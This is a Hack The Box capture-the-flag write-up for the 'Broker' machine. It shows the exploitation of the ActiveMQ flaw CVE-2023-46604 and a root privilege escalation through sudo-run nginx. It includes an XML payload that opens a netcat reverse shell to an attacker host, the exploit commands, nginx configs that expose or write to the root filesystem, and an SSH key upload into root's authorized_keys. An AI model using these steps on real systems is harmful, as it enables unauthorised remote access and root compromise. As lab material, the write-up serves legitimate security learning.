


# Hack The Box – Broker Write-Up
![](images/1.png)
## Machine Information

- **Platform:** Hack The Box
- **Machine:** Broker
- **Difficulty:** Easy
- **Operating System:** Linux
- **Initial Access:** Apache ActiveMQ vulnerability – CVE-2023-46604
- **Privilege Escalation:** Abusing sudo permissions on Nginx

## 1. Reconnaissance

### Port Scanning

As usual, we begin by scanning the target to identify open ports and determine which services are running.

First, configure the target and attacker VPN addresses:

**Attacker machine – Parrot OS:**

```bash
iamwhoiam㉿stp369:~$ export TARGET_IP='<TARGET_IP>'
iamwhoiam㉿stp369:~$ export ATTACKER_IP='<ATTACKER_VPN_IP>'
```

Now perform a full TCP port scan with service and default-script detection:

```bash
iamwhoiam㉿stp369:~$ nmap -sC -sV -p- --min-rate=3500 $TARGET_IP
```

### Scan Results

The scan identifies several open ports:

| Port | Service | Details |
|---|---|---|
| 22 | SSH | OpenSSH 8.9p1 |
| 80 | HTTP | nginx 1.18.0 |
| 1337 | HTTP | nginx directory listing |
| 1883 | MQTT | Message broker service |
| 5672 | AMQP | AMQP service |
| 8040 | HTTP | nginx – 403 Forbidden |
| 8080 | HTTP | nginx – 403 Forbidden |
| 8081 | HTTP | nginx – 403 Forbidden |
| 8161 | HTTP | Jetty 9.4.39 |
| 61613 | STOMP | Apache ActiveMQ |
| 61614 | HTTP | Jetty 9.4.39 |
| 61616 | OpenWire | Apache ActiveMQ 5.15.15 |

One particularly interesting finding is the presence of Apache ActiveMQ on ports `61613` and `61616`.

The web interface on port 8161 also identifies an `ActiveMQRealm` authentication requirement.

## 2. Identifying the ActiveMQ Vulnerability

After identifying Apache ActiveMQ, we investigate known vulnerabilities affecting the installed version.

The service reports:

```text
ProviderName: ActiveMQ
ProviderVersion: 5.15.15
```

During vulnerability research, we identify **CVE-2023-46604**, a remote code execution vulnerability affecting Apache ActiveMQ's OpenWire protocol implementation.

The vulnerability involves unsafe handling of serialized class information. An attacker can exploit it by supplying a crafted message that causes the target to load and instantiate a class, potentially executing commands on the server.

This gives us a promising route to initial access.

## 3. Initial Access – Apache ActiveMQ RCE

To exploit the vulnerability, we use a publicly available Go-based proof of concept.

The exploit requires an XML configuration file containing the command we want executed on the target.

### Preparing the XML Payload

We create a file named `poc.xml` on the attacker machine.

**Attacker machine:**

```bash
iamwhoiam㉿stp369:~$ nano poc.xml
```

The XML payload uses Java's `ProcessBuilder` to execute a reverse-shell command:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
       http://www.springframework.org/schema/beans
       http://www.springframework.org/schema/beans/spring-beans.xsd">

    <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
            <list>
                <value>bash</value>
                <value>-c</value>
                <value>busybox nc $ATTACKER_IP 4444 -e /bin/bash</value>
            </list>
        </constructor-arg>
    </bean>

</beans>
```

Make sure the `$ATTACKER_IP` value in the XML is replaced with the actual VPN address before serving the file. XML files served by Python's HTTP server do not automatically expand shell variables.

### Starting the HTTP Server

The target must be able to retrieve the XML payload, so we start a Python HTTP server from the directory containing `poc.xml`.

```bash
iamwhoiam㉿stp369:~$ python3 -m http.server 80
```

### Starting the Listener

In another attacker terminal, start Netcat to wait for the incoming connection:

```bash
iamwhoiam㉿stp369:~$ nc -lvnp 4444
```

### Executing the Exploit

After preparing the XML file and listener, we execute the Go exploit.

```bash
iamwhoiam㉿stp369:~$ git clone <EXPLOIT_REPOSITORY_URL>
iamwhoiam㉿stp369:~$ cd <EXPLOIT_DIRECTORY>
```

Run the exploit against the target:

```bash
iamwhoiam㉿stp369:~/exploit$ go run main.go -i $TARGET_IP -u http://$ATTACKER_IP/poc.xml
```

The exploit triggers the vulnerable ActiveMQ service to retrieve and process our XML payload.

If successful, the command executes on the target and connects back to our Netcat listener.

We now have an initial shell on the machine.

**Target machine – initial shell:**

```bash
activemq@broker:~$ whoami
activemq
```

We have successfully gained access as the `activemq` user.

---

## 4. Privilege Escalation – Nginx as Root

After obtaining the initial shell, we begin checking the system for possible privilege-escalation opportunities.

One of the first commands worth running is:

```bash
activemq@broker:~$ sudo -l
```

The output shows:

```text
Matching Defaults entries for activemq on broker:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin, use_pty

User activemq may run the following commands on broker:
    (ALL : ALL) NOPASSWD: /usr/sbin/nginx
```

This is an important discovery.

The `activemq` user can execute Nginx as root without supplying a password. Since Nginx supports custom configuration files, we can use this permission to access files with root privileges.

There are two useful approaches:

1. Configure Nginx to expose files from the root filesystem.
2. Configure Nginx to accept file uploads, allowing us to place an SSH public key in root's authorized keys.

### Method 1 – Reading Root Files Through Nginx

We begin by creating a custom Nginx configuration file in `/tmp`, since we do not have permission to modify the system-wide configuration.

```bash
activemq@broker:~$ nano /tmp/myrootwebserver.conf
```

Add the following configuration:

```nginx
user root;
worker_processes 3;

events {
    worker_connections 1024;
}

http {
    server {
        listen 7331;
        root /;
        autoindex on;
    }
}
```

The important settings are:

- `user root;` – runs Nginx workers as root.
- `listen 7331;` – makes the web server listen on port 7331.
- `root /;` – maps the web server document root to the filesystem root.
- `autoindex on;` – enables directory listings.

We then start Nginx using our custom configuration:

```bash
activemq@broker:/tmp$ sudo /usr/sbin/nginx -c /tmp/myrootwebserver.conf
```

Nginx now serves files from the root filesystem.

We can request the root flag through the locally running web server:

```bash
activemq@broker:/tmp$ curl http://127.0.0.1:7331/root/root.txt
```

Because the Nginx worker is running with root privileges, it can access files that the `activemq` user normally cannot read.

This provides a way to retrieve sensitive files, including the root flag.

---

## 5. Alternative Method – Obtaining a Root SSH Shell

Instead of only reading files, we can modify the Nginx configuration to enable HTTP file uploads.

Our goal is to place our SSH public key inside:

```text
/root/.ssh/authorized_keys
```

Once the public key is installed, we can authenticate as root using the corresponding private key.

### Step 1 – Generate an SSH Key Pair

On the attacker machine, generate a new SSH key pair:

```bash
iamwhoiam㉿stp369:~$ ssh-keygen -t rsa -b 4096
```

This creates two files:

```text
id_rsa
id_rsa.pub
```

- `id_rsa` is the private key. Keep it on the attacker machine.
- `id_rsa.pub` is the public key that will be installed on the target.

### Step 2 – Transfer the Public Key

Start a Python HTTP server from the directory containing `id_rsa.pub`.

**Attacker machine:**

```bash
iamwhoiam㉿stp369:~$ python3 -m http.server 80
```

On the target machine, download the public key:

**Target machine:**

```bash
activemq@broker:/tmp$ wget http://$ATTACKER_IP/id_rsa.pub
```

As with the earlier XML payload, replace `$ATTACKER_IP` with the actual attacker VPN address in this target-side command.

### Step 3 – Modify the Nginx Configuration

We now create another configuration file that enables the HTTP PUT method through the DAV module.

On the target machine:

```bash
activemq@broker:/tmp$ nano myrootwebserver.conf
```

Use the following configuration:

```nginx
user root;
worker_processes 3;

events {
    worker_connections 1024;
}

http {
    server {
        listen 7332;
        root /;
        autoindex on;
        dav_methods PUT;
    }
}
```

The important addition is:

```nginx
dav_methods PUT;
```

This enables HTTP PUT requests, allowing files to be uploaded to locations served by Nginx, subject to filesystem permissions.

### Step 4 – Start Nginx with the New Configuration

Run the Nginx binary with root privileges:

```bash
activemq@broker:/tmp$ sudo /usr/sbin/nginx -c /tmp/myrootwebserver.conf
```

The new server listens on port `7332`.

### Step 5 – Upload the SSH Public Key

We use an HTTP PUT request to place our public key in root's SSH configuration directory.

```bash
activemq@broker:/tmp$ curl -X PUT http://127.0.0.1:7332/root/.ssh/authorized_keys -d "$(cat id_rsa.pub)"
```

If the upload succeeds, the public key is written to:

```text
/root/.ssh/authorized_keys
```

This allows SSH authentication using the matching private key.

### Step 6 – Connect as Root

Return to the attacker machine and connect to the target using the generated private key:

```bash
iamwhoiam㉿stp369:~$ chmod 600 id_rsa
iamwhoiam㉿stp369:~$ ssh -i id_rsa root@$TARGET_IP
```

We should now obtain a root shell.

Verify the account:

```bash
root@broker:~# whoami
root
```

Finally, retrieve the root flag:

```bash
root@broker:~# cat /root/root.txt
```

---
![](images/2.png)

## 6. Attack Path Summary

1. Scanned the target with Nmap and identified several exposed services.
2. Identified Apache ActiveMQ running version 5.15.15.
3. Researched the service and discovered CVE-2023-46604.
4. Prepared an XML payload containing a reverse-shell command.
5. Hosted the payload using Python's HTTP server.
6. Executed the Go-based exploit and received a reverse shell as `activemq`.
7. Enumerated sudo permissions and discovered that Nginx could be executed as root without a password.
8. Created a custom Nginx configuration to expose the root filesystem.
9. Used the root-run Nginx service to read protected files.
10. Alternatively, enabled HTTP PUT and installed an SSH public key for root.
11. Connected over SSH and obtained root access.

## 7. Key Takeaways

- **Nmap:** Full port scanning and service identification are important when a machine exposes multiple services.
- **Apache ActiveMQ:** Older versions may be affected by serious remote code execution vulnerabilities.
- **CVE-2023-46604:** Demonstrates the impact of unsafe handling of OpenWire class information.
- **Reverse Shells:** Useful for obtaining interactive access after successful exploitation.
- **sudo Enumeration:** Always inspect `sudo -l` after gaining a foothold.
- **Nginx Configuration:** Custom configuration files can introduce serious security risks when a user can run Nginx as root.
- **HTTP PUT:** An improperly restricted upload configuration can allow unauthorized file creation.
- **SSH Authentication:** Public-key authentication can provide persistent access when a privileged account's authorized keys are writable.

## Conclusion

Broker demonstrates how an exposed and vulnerable Apache ActiveMQ service can provide an initial foothold into a Linux system. The privilege-escalation path is particularly interesting because the `activemq` account is allowed to execute Nginx as root.

By supplying a custom Nginx configuration, we can expose protected files or enable file uploads. Installing an SSH public key into root's authorized keys then provides a direct route to a root shell.

The main lesson is that allowing untrusted users to execute services such as Nginx with elevated privileges can be dangerous when they can also control the service configuration.

